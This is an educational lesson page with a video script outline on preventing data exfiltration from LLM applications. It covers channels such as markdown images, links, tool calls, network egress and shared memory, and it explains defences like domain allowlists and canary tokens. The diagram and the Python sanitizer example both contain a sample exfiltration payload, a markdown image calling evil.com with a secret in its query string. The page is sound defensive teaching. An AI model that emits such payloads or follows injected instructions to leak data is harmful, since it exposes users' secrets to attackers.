# Protect AI Systems from Data Leakage

- **Series:** AI Engineering → Phase 7: AI Security & Governance (#148)
- **Why it matters:** Injected or buggy models can smuggle sensitive data out through links, images, tool calls and plain answers.

## Overview
An attacker who cannot read your data can instruct the model to put it in an output channel they can see: a markdown image URL, a link, an email, an HTTP call. Without egress controls, the model becomes a data courier. List the channels data can leave through, then close or filter each.

## Diagram
```text
Attacker tricks model into sending data out via:

  [1 Output]  ![x](https://evil.com/?d=SECRET)  -> auto-fetched
  [2 Tools]   send_email(to=attacker) / http_get(url)
  [3 Network] outbound call to unapproved host
  [4 Memory]  cache or memory shared across users

Close each:  domain allowlist | recipient allowlist
             egress rules     | per-user isolation
Watch:       scan responses for secrets, PII, canary tokens
```
*Data leaves through channels; list them, then close or filter each.*

## How It Works
- Minimize what is in context: no secrets, only authorized and necessary data (#135, #140).
- **Output channels:** do not auto-render images or links to arbitrary domains; allowlist domains or strip URLs with query strings.
- **Tool channels:** restrict recipients, destinations and HTTP targets with allowlists; block internal addresses.
- **Network:** egress rules so the app reaches only approved hosts.
- Scan responses for secrets, PII patterns and canary tokens, and alert. Isolate memory and caches per user and tenant to stop cross-turn leaks.

## Example
Output: `[link removed] ok`. A rendered markdown image makes the browser fetch the URL automatically, which can carry data in the query string; allowlisting domains closes that channel.

```python
import re
ALLOWED = ("https://docs.mycorp.com/",)

def clean(md: str) -> str:
    def keep(m):
        return m.group(0) if m.group(2).startswith(ALLOWED) else "[link removed]"
    return re.sub(r"(!?\[[^\]]*\])\(([^)]+)\)", keep, md)

print(clean("![x](https://evil.com/?d=SECRET) ok"))
```

## Watch Out
- Combine layers: minimal context, output sanitization, egress allowlists, monitoring.
- Plant canary strings in sensitive docs and alert if they appear in outputs or outbound traffic.
- Test with known exfiltration payloads in your security suite (#149).
- Common mistake: securing the database but letting the UI render arbitrary model-generated images and links.

## Remember
Data leaves through channels, so close every one: output, tools, network and logs.

## Script Overview
- **Hook:** "A markdown image can steal your data. How?"
  - Show: Face-to-camera, then a markdown image tag with a secret in its URL.
- **Point 1:** "The model becomes a courier, putting data into any channel the attacker can see."
  - Show: The Diagram's top line and the four channels.
- **Point 2:** "List the channels: output links, tool calls, network and shared memory."
  - Show: The Diagram, highlighting each numbered channel in turn.
- **Point 3:** "Close each with allowlists and egress rules, and scan responses for secrets."
  - Show: The Diagram's Close and Watch lines.
- **Example:** "A disallowed image URL is replaced with [link removed]."
  - Show: The Python code block and its printed output.
- **Takeaway:** "Data leaves through channels, so close every one."
  - Show: Face-to-camera with the Remember line as a text overlay.
